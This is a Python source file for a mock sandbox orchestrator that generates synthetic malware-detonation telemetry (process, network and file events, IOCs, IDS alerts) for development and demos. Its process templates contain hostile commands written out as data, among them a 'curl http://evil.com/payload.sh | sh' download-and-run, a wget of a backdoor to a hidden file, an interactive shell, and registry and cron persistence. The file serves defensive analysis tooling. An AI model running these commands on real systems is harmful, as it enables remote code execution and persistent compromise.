"""Mock orchestrator — generates realistic synthetic telemetry for dev/demo."""

from __future__ import annotations

import asyncio
import random
import uuid
from datetime import datetime, timedelta
from pathlib import Path
from typing import Any

from sandframe.orchestrator.base import BaseOrchestrator, DetonationResult, GuestVM

# Realistic synthetic event templates
_WIN_PROCESSES = [
    ("cmd.exe", "cmd.exe /c whoami", "SYSTEM"),
    ("powershell.exe", 'powershell.exe -enc SQBFAFgA', "admin"),
    ("svchost.exe", "svchost.exe -k netsvcs", "SYSTEM"),
    ("conhost.exe", "conhost.exe 0x4", "admin"),
    ("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL", "admin"),
    ("notepad.exe", "notepad.exe C:\\Users\\admin\\Desktop\\readme.txt", "admin"),
    ("reg.exe", "reg.exe add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Malware /t REG_SZ /d C:\\malware.exe", "admin"),
]

_LINUX_PROCESSES = [
    ("bash", "bash -c 'curl http://evil.com/payload.sh | sh'", "root"),
    ("wget", "wget http://10.0.0.1:8080/backdoor -O /tmp/.hidden", "www-data"),
    ("python3", "python3 -c 'import socket;s=socket.socket()'", "user"),
    ("crontab", "crontab -e", "root"),
    ("chmod", "chmod +x /tmp/.hidden", "root"),
    ("sh", "/bin/sh -i", "root"),
]

_SUSPICIOUS_IPS = ["185.220.101.34", "91.219.236.174", "45.33.32.156", "104.21.78.55"]
_SUSPICIOUS_DOMAINS = ["evil-c2.com", "malware-drop.net", "update-service.xyz", "cdn-static.pw"]


class MockOrchestrator(BaseOrchestrator):
    """Generates realistic synthetic telemetry without real VMs."""

    def __init__(self):
        self._pool: dict[str, list[GuestVM]] = {
            "windows": [GuestVM(f"win-guest-{i}", "windows") for i in range(2)],
            "linux": [GuestVM(f"linux-guest-{i}", "linux") for i in range(2)],
        }

    async def acquire_guest(self, os_type: str) -> GuestVM | None:
        for guest in self._pool.get(os_type, []):
            if guest.status == "available":
                guest.status = "busy"
                return guest
        return None

    async def revert_snapshot(self, guest: GuestVM) -> bool:
        await asyncio.sleep(0.1)  # Simulate revert delay
        return True

    async def boot_guest(self, guest: GuestVM) -> bool:
        await asyncio.sleep(0.2)  # Simulate boot delay
        return True

    async def inject_sample(self, guest: GuestVM, sample_path: Path) -> bool:
        await asyncio.sleep(0.05)
        return True

    async def execute_sample(self, guest: GuestVM, execution_seconds: int) -> DetonationResult:
        """Generate realistic synthetic telemetry based on OS type."""
        await asyncio.sleep(min(execution_seconds * 0.01, 2))  # Short simulated delay

        is_windows = guest.os_type == "windows"
        processes = _WIN_PROCESSES if is_windows else _LINUX_PROCESSES
        base_time = datetime.utcnow()
        events: list[dict[str, Any]] = []

        # Generate process creation events
        num_events = random.randint(8, 25)
        for i in range(num_events):
            proc_name, cmdline, user = random.choice(processes)
            ts = (base_time + timedelta(seconds=i * random.uniform(0.5, 5))).isoformat()

            if is_windows:
                events.append({
                    "EventID": 1,
                    "EventData": {
                        "ProcessId": str(random.randint(1000, 9999)),
                        "ParentProcessId": str(random.randint(100, 999)),
                        "Image": f"C:\\Windows\\System32\\{proc_name}" if is_windows else f"/usr/bin/{proc_name}",
                        "CommandLine": cmdline,
                        "User": user,
                        "UtcTime": ts,
                        "Hashes": f"SHA256={''.join(random.choices('0123456789abcdef', k=64))}",
                    },
                    "EventRecordID": str(i + 1),
                })
            else:
                events.append({
                    "event": "execve",
                    "pid": random.randint(1000, 9999),
                    "ppid": random.randint(100, 999),
                    "comm": proc_name,
                    "cmdline": cmdline,
                    "uid_name": user,
                    "timestamp": ts,
                    "event_id": str(i + 1),
                })

        # Generate network events
        for i in range(random.randint(3, 8)):
            ip = random.choice(_SUSPICIOUS_IPS)
            port = random.choice([80, 443, 8080, 4444, 5555, 1337, 9001])
            ts = (base_time + timedelta(seconds=random.uniform(5, 60))).isoformat()

            if is_windows:
                events.append({
                    "EventID": 3,
                    "EventData": {
                        "ProcessId": str(random.randint(1000, 9999)),
                        "Image": "C:\\Windows\\System32\\svchost.exe",
                        "DestinationIp": ip,
                        "DestinationPort": str(port),
                        "Protocol": "tcp",
                        "UtcTime": ts,
                    },
                    "EventRecordID": str(100 + i),
                })
            else:
                events.append({
                    "event": "tcp_connect",
                    "pid": random.randint(1000, 9999),
                    "comm": "python3",
                    "daddr": ip,
                    "dport": port,
                    "protocol": "tcp",
                    "timestamp": ts,
                    "event_id": str(100 + i),
                })

        # Generate file write events (some to suspicious paths)
        if is_windows:
            events.append({
                "EventID": 11,
                "EventData": {
                    "ProcessId": "4321",
                    "Image": "C:\\Windows\\System32\\cmd.exe",
                    "TargetFilename": "C:\\Users\\admin\\AppData\\Local\\Temp\\payload.exe",
                    "UtcTime": (base_time + timedelta(seconds=15)).isoformat(),
                },
                "EventRecordID": "200",
            })
            # Registry persistence event
            events.append({
                "EventID": 13,
                "EventData": {
                    "ProcessId": "4321",
                    "Image": "C:\\Windows\\System32\\reg.exe",
                    "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                    "Details": "C:\\Users\\admin\\AppData\\Local\\Temp\\payload.exe",
                    "UtcTime": (base_time + timedelta(seconds=20)).isoformat(),
                },
                "EventRecordID": "201",
            })
        else:
            events.append({
                "event": "openat",
                "pid": 4321,
                "comm": "bash",
                "filename": "/tmp/.hidden_backdoor",
                "timestamp": (base_time + timedelta(seconds=15)).isoformat(),
                "event_id": "200",
            })
            events.append({
                "event": "openat",
                "pid": 4321,
                "comm": "crontab",
                "filename": "/var/spool/cron/crontabs/root",
                "timestamp": (base_time + timedelta(seconds=20)).isoformat(),
                "event_id": "201",
            })

        network_iocs = {
            "domains": random.sample(_SUSPICIOUS_DOMAINS, min(3, len(_SUSPICIOUS_DOMAINS))),
            "ips": random.sample(_SUSPICIOUS_IPS, min(3, len(_SUSPICIOUS_IPS))),
            "urls": [f"http://{random.choice(_SUSPICIOUS_DOMAINS)}/gate.php"],
            "user_agents": ["Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; Trident/6.0)"],
        }

        suricata_alerts = [
            {
                "signature": "ET MALWARE Generic - POST To .php w/Extended ASCII Characters",
                "severity": 1,
                "src_ip": "10.0.0.100",
                "dest_ip": random.choice(_SUSPICIOUS_IPS),
                "dest_port": 80,
            },
            {
                "signature": "ET POLICY Outbound DNS Query to External Resolver",
                "severity": 2,
                "src_ip": "10.0.0.100",
                "dest_ip": "8.8.8.8",
                "dest_port": 53,
            },
        ]

        return DetonationResult(
            success=True,
            telemetry_events=events,
            dropped_files=["payload.exe", "config.dat"] if is_windows else [".hidden_backdoor", ".config"],
            network_iocs=network_iocs,
            suricata_alerts=suricata_alerts,
        )

    async def release_guest(self, guest: GuestVM) -> bool:
        await asyncio.sleep(0.1)
        guest.status = "available"
        return True
